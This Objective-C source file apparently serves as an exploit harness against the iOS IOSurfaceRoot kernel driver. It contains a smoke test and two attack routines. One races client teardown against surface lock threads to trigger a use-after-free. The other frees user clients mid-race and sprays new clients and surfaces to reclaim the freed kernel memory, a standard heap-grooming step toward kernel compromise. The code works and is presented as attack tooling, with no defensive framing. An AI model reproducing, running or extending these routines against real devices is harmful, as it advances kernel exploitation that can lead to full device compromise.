#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <CoreFoundation/CoreFoundation.h>
#import <mach/mach.h>
#import <pthread.h>
#import <dlfcn.h>
#import <unistd.h>
#import "ProbeLog.h"
#import "Probes.h"

typedef struct __IOSurface *IOSurfaceRef;
typedef IOSurfaceRef (*IOSurfaceCreateFn)(CFDictionaryRef);
typedef void *(*IOSurfaceGetBaseAddressFn)(IOSurfaceRef);
typedef kern_return_t (*IOSurfaceLockFn)(IOSurfaceRef, uint32_t, uint32_t *);
typedef kern_return_t (*IOSurfaceUnlockFn)(IOSurfaceRef, uint32_t, uint32_t *);

static IOSurfaceCreateFn gCreate = NULL;
static IOSurfaceGetBaseAddressFn gBase = NULL;
static IOSurfaceLockFn gLock = NULL;
static IOSurfaceUnlockFn gUnlock = NULL;

static BOOL LoadIOSurface(void) {
    if (gCreate) return YES;
    const char *paths[] = {
        "/System/Library/Frameworks/IOSurface.framework/IOSurface",
        "/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface",
        "IOSurface.framework/IOSurface",
    };
    void *h = NULL;
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        h = dlopen(paths[i], RTLD_NOW);
        if (h) break;
    }
    if (!h) {
        [[ProbeLog shared] log:@"IOSurface: dlopen failed: %s", dlerror()];
        return NO;
    }
    gCreate = (IOSurfaceCreateFn)dlsym(h, "IOSurfaceCreate");
    gBase = (IOSurfaceGetBaseAddressFn)dlsym(h, "IOSurfaceGetBaseAddress");
    gLock = (IOSurfaceLockFn)dlsym(h, "IOSurfaceLock");
    gUnlock = (IOSurfaceUnlockFn)dlsym(h, "IOSurfaceUnlock");
    if (!gCreate || !gBase || !gLock || !gUnlock) {
        [[ProbeLog shared] log:@"IOSurface: dlsym incomplete create=%p base=%p lock=%p unlock=%p",
            gCreate, gBase, gLock, gUnlock];
        return NO;
    }
    return YES;
}

static IOSurfaceRef CreateBGRA(uint32_t w, uint32_t h, size_t alloc) {
    CFMutableDictionaryRef d = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    int n;
    n = (int)w; CFNumberRef wv = CFNumberCreate(NULL, kCFNumberIntType, &n);
    n = (int)h; CFNumberRef hv = CFNumberCreate(NULL, kCFNumberIntType, &n);
    n = 4;      CFNumberRef bv = CFNumberCreate(NULL, kCFNumberIntType, &n);
    int fmt = 0x42475241; // 'BGRA'
    CFNumberRef fv = CFNumberCreate(NULL, kCFNumberIntType, &fmt);
    CFNumberRef av = CFNumberCreate(NULL, kCFNumberSInt64Type, &alloc);

    CFDictionarySetValue(d, CFSTR("IOSurfaceWidth"), wv);
    CFDictionarySetValue(d, CFSTR("IOSurfaceHeight"), hv);
    CFDictionarySetValue(d, CFSTR("IOSurfaceBytesPerElement"), bv);
    CFDictionarySetValue(d, CFSTR("IOSurfacePixelFormat"), fv);
    CFDictionarySetValue(d, CFSTR("IOSurfaceAllocSize"), av);

    IOSurfaceRef s = gCreate(d);
    CFRelease(wv); CFRelease(hv); CFRelease(bv); CFRelease(fv); CFRelease(av);
    CFRelease(d);
    return s;
}

void ProbeIOSurface_Smoke(void) {
    if (!LoadIOSurface()) return;
    IOSurfaceRef s = CreateBGRA(64, 4, 64 * 4 * 4);
    if (!s) {
        [[ProbeLog shared] log:@"IOSurface smoke: create failed"];
        return;
    }
    void *base = gBase(s);
    [[ProbeLog shared] log:@"IOSurface smoke: surface=%p base=%p", s, base];
    CFRelease((CFTypeRef)s);
}

typedef struct {
    IOSurfaceRef surface;
    volatile int stop;
} UAFThreadCtx;

static void *UAFThread(void *arg) {
    UAFThreadCtx *ctx = (UAFThreadCtx *)arg;
    uint32_t seed = 0;
    while (!ctx->stop) {
        gLock(ctx->surface, 0, &seed);
        gUnlock(ctx->surface, 0, &seed);
    }
    return NULL;
}

static void RunUAFRound(int round) {
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot"));
    if (!svc) return;

    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    if (kr != KERN_SUCCESS || !conn) {
        [[ProbeLog shared] log:@"UAF round %d: IOServiceOpen kr=0x%x", round, kr];
        IOObjectRelease(svc);
        return;
    }

    mach_port_t wp = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wp);
    mach_port_insert_right(mach_task_self(), wp, wp, MACH_MSG_TYPE_MAKE_SEND);
    uint64_t in[3] = { 1, 2, 3 };
    uint64_t ref = 0x1122334455667788ULL;
    uint32_t soc = 0;
    kr = IOConnectCallAsyncMethod(conn, 17, wp, &ref, 1,
                                  NULL, 0, in, sizeof(in), NULL, &soc, NULL, NULL);
    if (round % 10 == 0) {
        [[ProbeLog shared] log:@"UAF round %d: register kr=0x%x", round, kr];
    }

    IOSurfaceRef s = CreateBGRA(64, 4, 64 * 4 * 4);
    if (!s) {
        [[ProbeLog shared] log:@"UAF round %d: surface create failed", round];
        IOServiceClose(conn);
        mach_port_deallocate(mach_task_self(), wp);
        mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);
        IOObjectRelease(svc);
        return;
    }

    UAFThreadCtx ctx = { .surface = s, .stop = 0 };
    pthread_t th[4];
    int made = 0;
    for (int i = 0; i < 4; i++) {
        if (pthread_create(&th[i], NULL, UAFThread, &ctx) == 0) made++;
    }

    usleep(200 + (round % 40) * 25);
    IOServiceClose(conn);
    usleep(400);

    ctx.stop = 1;
    for (int i = 0; i < made; i++) pthread_join(th[i], NULL);
    CFRelease((CFTypeRef)s);
    mach_port_deallocate(mach_task_self(), wp);
    mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);
    IOObjectRelease(svc);
}

void ProbeIOSurface_UAF(void) {
    if (!LoadIOSurface()) return;
    [[ProbeLog shared] log:@"UAF: start (200 rounds, no MTE expected on A16)"];

    for (int i = 0; i < 200; i++) {
        RunUAFRound(i);
        if ((i % 10) == 9) {
            [[ProbeLog shared] log:@"UAF: completed round %d", i];
        }
        usleep(1000);
    }

    [[ProbeLog shared] log:@"UAF: finished 200 rounds without panic (may still have hit silently)"];
}

static io_connect_t OpenSurfaceRoot(void) {
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot"));
    if (!svc) return 0;
    io_connect_t conn = 0;
    IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    return conn;
}

void ProbeIOSurface_Spray(void) {
    if (!LoadIOSurface()) return;
    [[ProbeLog shared] log:@"IOSurface spray: start (multi-client reclaim test)"];

    mach_port_t wp = MACH_PORT_NULL;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &wp);
    mach_port_insert_right(mach_task_self(), wp, wp, MACH_MSG_TYPE_MAKE_SEND);

    uint64_t in[3] = { 1, 2, 3 };
    uint64_t ref = 0x1122334455667788ULL;
    uint32_t soc = 0;

    for (int round = 0; round < 40; round++) {
        io_connect_t keep[8] = {0};
        for (int i = 0; i < 8; i++) {
            keep[i] = OpenSurfaceRoot();
            if (keep[i]) {
                IOConnectCallAsyncMethod(keep[i], 17, wp, &ref, 1,
                                         NULL, 0, in, sizeof(in), NULL, &soc, NULL, NULL);
            }
        }

        IOSurfaceRef surf[4] = {0};
        for (int i = 0; i < 4; i++) surf[i] = CreateBGRA(64, 4, 64 * 4 * 4);

        UAFThreadCtx ctx = { .surface = surf[0], .stop = 0 };
        pthread_t th[4];
        int made = 0;
        if (surf[0]) {
            for (int i = 0; i < 4; i++) {
                if (pthread_create(&th[i], NULL, UAFThread, &ctx) == 0) made++;
            }
        }

        usleep(200 + (round % 20) * 50);

        // Free half of the registered clients while lock traffic is running.
        for (int i = 0; i < 4; i++) {
            if (keep[i]) { IOServiceClose(keep[i]); keep[i] = 0; }
        }

        // Spray new clients to reclaim the freed user-client slots.
        for (int i = 0; i < 32; i++) {
            io_connect_t c = OpenSurfaceRoot();
            if (c) IOServiceClose(c);
        }

        // Spray surfaces to churn the IOSurface zone.
        for (int i = 0; i < 64; i++) {
            IOSurfaceRef s = CreateBGRA(64, 4, 64 * 4 * 4);
            if (s) CFRelease((CFTypeRef)s);
        }

        ctx.stop = 1;
        for (int i = 0; i < made; i++) pthread_join(th[i], NULL);
        for (int i = 0; i < 4; i++) if (surf[i]) CFRelease((CFTypeRef)surf[i]);
        for (int i = 4; i < 8; i++) if (keep[i]) IOServiceClose(keep[i]);

        if ((round % 5) == 4) {
            [[ProbeLog shared] log:@"IOSurface spray: completed round %d", round];
        }
    }

    mach_port_deallocate(mach_task_self(), wp);
    mach_port_mod_refs(mach_task_self(), wp, MACH_PORT_RIGHT_RECEIVE, -1);
    [[ProbeLog shared] log:@"IOSurface spray: finished 40 rounds without panic"];
}
